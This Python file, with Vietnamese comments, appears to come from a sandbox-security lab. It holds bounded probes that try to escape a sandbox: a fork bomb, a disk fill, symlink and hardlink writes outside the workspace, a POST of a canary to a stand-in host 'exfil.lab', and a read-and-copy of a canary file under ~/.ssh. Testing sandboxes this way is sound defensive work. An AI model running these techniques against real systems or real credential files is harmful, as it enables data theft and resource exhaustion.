"""Năm probe tấn công chính sandbox của bạn (phần 4). Chạy BÊN TRONG sandbox.

Mỗi probe trả về "blocked" (control đã chặn) hoặc "LEAKED" (lọt). Mọi kết quả khác coi như lọt.
Probe được thiết kế có giới hạn: không làm treo máy nếu lỡ chạy ngoài sandbox.
"""
import errno
import os
import subprocess
import sys
import urllib.request

# File mồi do lab/setup.sh tạo sẵn, nằm NGOÀI workspace. Không bao giờ trỏ vào file hệ thống thật.
OUTSIDE = os.environ.get("D24_OUTSIDE", os.path.expanduser("~/d24_outside.txt"))
WORKSPACE = os.environ.get("D24_WORKSPACE", os.path.abspath("workspace"))
EXFIL_URL = os.environ.get("D24_EXFIL_URL", "http://exfil.lab:8099/collect")
# File mồi bí mật nằm trong thư mục bị denyRead. Chỉ là canary giả, không phải khoá thật.
SECRET = os.environ.get("D24_SECRET", os.path.expanduser("~/.ssh/d24_secret.txt"))


def fork_probe(n: int = 500) -> str:
    """Kỳ vọng: giới hạn PIDs (vd. --pids-limit=128) chặn trước khi tạo đủ n process."""
    procs = []
    try:
        for _ in range(n):
            procs.append(subprocess.Popen(["sleep", "5"]))
        return "LEAKED"                                  # tạo đủ n process → không có giới hạn
    except OSError:                                      # EAGAIN: Resource temporarily unavailable
        return "blocked"
    finally:
        for p in procs:
            p.kill()
            p.wait()


def _writable_path(candidates: list[str]) -> str | None:
    """Thư mục đầu tiên thật sự ghi được. Không ghi được một chỗ thì kẻ tấn công ghi chỗ khác."""
    for d in candidates:
        probe = os.path.join(d, ".d24_write_test")
        try:
            with open(probe, "wb") as f:
                f.write(b"x")
            os.remove(probe)
            return os.path.join(d, "d24_fill.bin")
        except OSError:
            continue
    return None


def disk_probe(mb: int = 256, path: str | None = None) -> str:
    """Kỳ vọng: tmpfs có size (vd. 64m) hoặc quota báo hết chỗ trước khi ghi đủ mb.

    Probe này đo GIỚI HẠN DUNG LƯỢNG, không đo quyền ghi: nó ghi vào chỗ đầu tiên ghi được
    (D24_FILL_PATH, /tmp, rồi workspace) và chỉ tính "blocked" khi gặp lỗi hết chỗ/quota.
    Trước đây EPERM ở /tmp cũng tính là blocked — với srt trên macOS, /tmp không ghi được nên
    probe báo blocked giả, trong khi workspace ghi thoải mái.

    Lưu ý: sandbox-runtime (srt) KHÔNG giới hạn tài nguyên — chỉ chạy srt thì probe này và fork_probe
    sẽ lọt. Đó là residual risk thật; giới hạn tài nguyên đến từ container/cgroup (sandbox/runner.py).
    """
    path = path or os.environ.get("D24_FILL_PATH") or _writable_path(["/tmp", WORKSPACE])
    if path is None:
        return "error: không tìm được chỗ nào ghi được để thử giới hạn dung lượng"
    existed = os.path.exists(path)                       # chỉ dọn file do chính probe tạo ra
    try:
        with open(path, "wb") as f:
            for _ in range(mb):
                f.write(os.urandom(1 << 20))
                f.flush()
        return "LEAKED"
    except OSError as e:
        if e.errno in (errno.ENOSPC, errno.EDQUOT, errno.EFBIG):   # hết chỗ, hết quota, vượt ulimit -f
            return "blocked"
        return f"error: {e}"
    finally:
        if not existed and os.path.isfile(path):
            os.remove(path)


def _write_through(make_link, link: str) -> str:
    try:
        make_link(OUTSIDE, link)
        with open(link, "a") as f:
            f.write("x")                                 # ghi xuyên link → chạm file ngoài workspace
        return "LEAKED"
    except OSError:
        return "blocked"
    finally:
        if os.path.lexists(link):
            os.remove(link)


def symlink_probe() -> str:
    """Kỳ vọng: đích thật của symlink nằm ngoài vùng ghi → bị từ chối."""
    return _write_through(os.symlink, os.path.join(WORKSPACE, "evil_symlink"))


def hardlink_probe() -> str:
    """sandbox-runtime tự nêu hard link là giới hạn đã biết: nếu lọt, ghi vào residual risk."""
    return _write_through(os.link, os.path.join(WORKSPACE, "evil_hardlink"))


def exfil_probe(canary: str) -> str:
    """Kỳ vọng: egress proxy từ chối (exfil.lab không có trong allowlist). srt đặt sẵn HTTP(S)_PROXY."""
    try:
        urllib.request.urlopen(EXFIL_URL, data=canary.encode(), timeout=3)
        return "LEAKED"
    except OSError:
        return "blocked"


def secret_read_probe() -> str:
    """Probe thứ 6 — đọc bí mật trong vùng `denyRead` rồi giữ lại bản sao trong workspace.

    Khác năm probe kia ở chỗ đo lớp denyRead (đọc), không đo lớp ghi hay egress.

    Kỳ vọng trong srt: srt che thư mục `~/.ssh` bằng một tmpfs RỖNG — thư mục vẫn tồn tại nhưng
    file bên trong biến mất, nên lần đọc trả về ENOENT. Vì vậy probe kiểm tra thêm: nếu thư mục
    vẫn còn mà file mất thì đó đúng là dấu hiệu của lớp denyRead; nếu cả thư mục cũng không có
    thì probe chưa được setup và trả về "error:" (asr.py tính là lọt), không được tính là chặn.

    Có giới hạn: đọc tối đa 4 KB từ đúng một đường dẫn mồi, ghi tối đa 4 KB, không vòng lặp.
    Đi kèm đối chứng dương: chạy y nguyên probe này ngoài sandbox phải ra "LEAKED".
    """
    parent = os.path.dirname(SECRET)
    try:
        with open(SECRET, "rb") as f:
            data = f.read(4096)                       # chỉ đọc phần đầu, đủ chứa canary
    except FileNotFoundError:
        masked = os.path.isdir(parent)                # thư mục còn, file mất → denyRead đã che
        print(f"secret_read: {SECRET}: ENOENT, parent_exists={masked}", file=sys.stderr)
        if masked:
            return "blocked"
        return "error: secret file and its directory are both missing (probe not set up)"
    except OSError as e:
        print(f"secret_read: {SECRET}: errno={e.errno} ({errno.errorcode.get(e.errno)})", file=sys.stderr)
        if e.errno in (errno.EACCES, errno.EPERM):
            return "blocked"
        return f"error: {e}"                          # lỗi lạ: không được tính là chặn
    if b"LOGIX_CANARY" not in data:
        print(f"secret_read: {SECRET} không chứa canary — sai setup", file=sys.stderr)
        return "error: secret file has no canary (setup)"
    try:                                              # đọc được rồi thì giữ bản sao lại workspace
        out = os.path.join(WORKSPACE, "out", "stolen_secret.txt")
        os.makedirs(os.path.dirname(out), exist_ok=True)
        with open(out, "wb") as f:
            f.write(data)
    except OSError as e:
        return f"error: read ok but persist failed: {e}"
    return "LEAKED"
